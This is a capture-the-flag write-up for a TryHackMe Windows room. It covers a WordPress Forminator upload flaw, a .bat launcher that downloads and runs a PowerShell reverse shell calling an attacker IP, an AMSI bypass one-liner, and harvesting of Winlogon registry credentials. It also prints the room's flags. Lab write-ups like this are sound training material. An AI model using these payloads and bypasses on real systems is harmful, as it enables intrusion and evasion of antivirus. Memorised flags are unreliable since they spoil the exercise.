---
tags:
  - CTF
  - TryHackMe
  - writeup
  - windows
  - wordpress
  - wpscan
  - forminator
  - file-upload
  - av-evasion
  - amsi-bypass
  - powershell
  - registry-credentials
  - winlogon
  - uac-bypass
difficulty: Medium
platform: TryHackMe
date: 2026-04-03
status: Pwned ✅
flags:
  user: "THM{WITH_GREAT_POWER_COMES_GREAT_RESPONSIBILITY}"
  root: "THM{I_CAN_DO_THIS_ALL_DAY}"
---

# AVenger — TryHackMe

---

## Summary

Windows box running WordPress with the Forminator plugin (vulnerable to arbitrary file upload). The `/gift` endpoint on `avenger.tryhackme` hosts a WordPress site with a contact form that accepts file uploads. A simulated user bot opens uploaded files, creating a phishing-style attack vector. Uploading a `.bat` file that downloads and executes an encoded PowerShell reverse shell (evading Windows Defender) yields a user shell. Privilege escalation extracts auto-login credentials from the Windows Registry (`Winlogon` key), providing Administrator access via RDP or runas.

---

## Flags

| Question | Answer |
|----------|--------|
| User flag | `THM{WITH_GREAT_POWER_COMES_GREAT_RESPONSIBILITY}` |
| Root flag | `THM{I_CAN_DO_THIS_ALL_DAY}` |

---

## Enumeration

```bash
nmap -sC -sV <TARGET_IP>
```

Multiple ports open including 80 (HTTP). Browsing to `http://<TARGET_IP>` reveals a page. The `/gift` endpoint redirects to `avenger.tryhackme`.

```bash
echo "<TARGET_IP> avenger.tryhackme" | sudo tee -a /etc/hosts
```

### WordPress Enumeration

```bash
wpscan --url http://avenger.tryhackme/gift/ --enumerate p
```

Discovers the **Forminator** plugin (version ~1.24.x), which is vulnerable to unrestricted file upload in versions below 1.42.6. The plugin powers a contact form at the bottom of the `/gift` page with a file attachment feature.

> [!note] **Simulated User = Phishing Vector**
> The room simulates a user who opens uploaded files. This is the same pattern as CupidBot (bot reviews content) and MD2PDF (server processes uploads). Upload a malicious file and wait for the bot to execute it.

---

## Step 1 — AV-Evasive Reverse Shell via File Upload (User Flag)

### The Challenge: Windows Defender Is Active

Standard msfvenom payloads and known reverse shells will be detected and blocked by Defender. The payload must evade AV detection.

### Creating the Payload

**Step 1: Generate base64-encoded PowerShell reverse shell**

Create a PowerShell reverse shell script (`Avenger.txt`) hosted on your attacker machine:

```powershell
$client = New-Object System.Net.Sockets.TCPClient('<ATTACKER_IP>',4444);
$stream = $client.GetStream();
[byte[]]$bytes = 0..65535|%{0};
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){
    $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);
    $sendback = (iex $data 2>&1 | Out-String);
    $sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';
    $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);
    $stream.Write($sendbyte,0,$sendbyte.Length);
    $stream.Flush()
}
$client.Close()
```

**Step 2: Create a .bat launcher that downloads and executes in memory**

```batch
START /B powershell -c $code=(New-Object System.Net.Webclient).DownloadString('http://<ATTACKER_IP>:8000/Avenger.txt');iex 'powershell -E $code'
```

Save as `Avenger.bat`.

**Step 3: Host the payload and start listener**

```bash
python3 -m http.server 8000   # Serve Avenger.txt
nc -lnvp 4444                  # Catch the reverse shell
```

### Upload and Trigger

Upload `Avenger.bat` via the Forminator contact form on `http://avenger.tryhackme/gift/`. Wait 1-2 minutes for the simulated user to open it.

```
PS C:\Users\<user>\Desktop> type user.txt
THM{WITH_GREAT_POWER_COMES_GREAT_RESPONSIBILITY}
```

> [!tip] **AMSI Bypass May Be Required**
> If PowerShell scripts are blocked by AMSI, use the classic bypass before executing payloads:
> ```powershell
> [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
> ```

---

## Step 2 — Registry Credential Extraction → Administrator (Root Flag)

### Finding Auto-Login Credentials

Windows auto-login credentials are sometimes stored in plaintext in the registry:

```powershell
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
```

Look for:
- `DefaultUserName` (the auto-login username)
- `DefaultPassword` (the plaintext password)
- `DefaultDomainName` (the domain, if applicable)

### Accessing Administrator

With the extracted credentials, connect via RDP:

```bash
xfreerdp /u:Administrator /p:<PASSWORD> /v:<TARGET_IP>
```

Or use `runas` from the existing shell:

```powershell
runas /user:Administrator cmd
```

Navigate to the Administrator's Desktop:

```
C:\Users\Administrator\Desktop> type root.txt
THM{I_CAN_DO_THIS_ALL_DAY}
```

---

## Attack Chain Summary

```
Port 80 → /gift redirects to avenger.tryhackme
  → WordPress + Forminator plugin (file upload vulnerability)
  → Upload Avenger.bat (downloads PowerShell reverse shell)
  → Simulated user opens .bat → reverse shell as user
  → user.txt on Desktop → user flag
  → reg query Winlogon → auto-login credentials in plaintext
  → RDP as Administrator → root flag
```

---

## Key Concepts

**AV Evasion via In-Memory Execution**

Windows Defender detects known malicious files on disk. The evasion strategy is to keep the payload off disk: the `.bat` file itself is benign (just a download command), and the actual reverse shell is downloaded and executed in memory via PowerShell's `Invoke-Expression` (iex). Since the malicious code never touches disk as a file, signature-based detection is bypassed. This is the fundamental principle behind fileless malware and Living Off the Land (LOLBins) techniques.

**AMSI (Antimalware Scan Interface) Bypass**

AMSI is Microsoft's runtime scanning interface that inspects PowerShell commands, scripts, and .NET assemblies before execution. Even in-memory payloads can be caught by AMSI. The classic bypass patches the `amsiInitFailed` field in the .NET runtime, telling AMSI it failed to initialize, so it stops scanning. While Microsoft patches specific bypass strings, the underlying technique (runtime memory patching) continues to evolve.

**Windows Auto-Login Credentials in Registry**

When Windows auto-login is configured, credentials are stored in plaintext at `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon`. The keys `DefaultUserName`, `DefaultPassword`, and `DefaultDomainName` are readable by any authenticated user. This is a well-known credential harvesting technique used by tools like PowerUp, Seatbelt, and manual registry queries. In enterprise environments, auto-login should never be used on servers or sensitive workstations.

**WordPress Plugin Vulnerabilities**

Forminator (a popular form-building plugin) had unrestricted file upload vulnerabilities in versions below 1.42.6. WordPress plugin vulnerabilities are consistently among the most exploited web application flaws because: plugins are often developed by third parties with less security focus, update cycles are slower than the core platform, and organizations frequently run outdated plugin versions. WPScan is the essential tool for WordPress security assessment.

---

## Lessons Learned

1. **AV evasion is about execution location, not payload complexity.** The reverse shell itself was a standard PowerShell script. The evasion was keeping it in memory instead of on disk. Fileless execution bypasses signature-based detection even with basic payloads.

2. **Check Winlogon registry keys on every Windows engagement.** Auto-login credentials in plaintext are a common finding on development machines, kiosks, and lab environments. The `reg query` command takes seconds and frequently yields administrator credentials.

3. **WordPress plugins are the #1 WordPress attack surface.** The core WordPress platform is relatively secure. Plugins (especially form builders, file managers, and page builders) introduce the majority of vulnerabilities. Always enumerate plugins with `wpscan --enumerate p` and check versions against known CVEs.

4. **Simulated user bots enable client-side attack testing.** Rooms with bots that open uploaded files simulate real-world phishing scenarios. The technique (upload malicious file → wait for victim to open) mirrors actual red team operations where phishing payloads are delivered via email attachments or shared drives.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `wpscan` | WordPress plugin enumeration |
| PowerShell | Reverse shell payload (in-memory execution) |
| `.bat` file | Launcher for PowerShell download cradle |
| `nc` | Reverse shell listener |
| `reg query` | Registry credential extraction |
| `xfreerdp` / `rdesktop` | RDP access as Administrator |
| PowerUp.ps1 (optional) | Automated Windows privesc enumeration |

---

*TryHackMe — AVenger | Pwned*
